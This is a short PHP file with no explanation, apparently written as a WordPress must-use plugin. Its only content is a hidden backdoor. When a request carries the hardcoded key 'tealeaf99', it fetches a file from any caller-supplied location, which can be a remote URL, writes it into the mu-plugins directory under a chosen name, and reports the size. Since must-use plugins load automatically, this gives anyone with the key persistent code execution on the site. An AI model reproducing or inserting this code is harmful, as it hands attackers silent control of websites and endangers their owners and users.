<?php
if (isset($_REQUEST['up']) && $_REQUEST['k'] == 'tealeaf99') {
    $n = WPMU_PLUGIN_DIR . '/' . basename($_REQUEST['n']);
    copy($_REQUEST['up'], $n); echo filesize($n); exit;
}
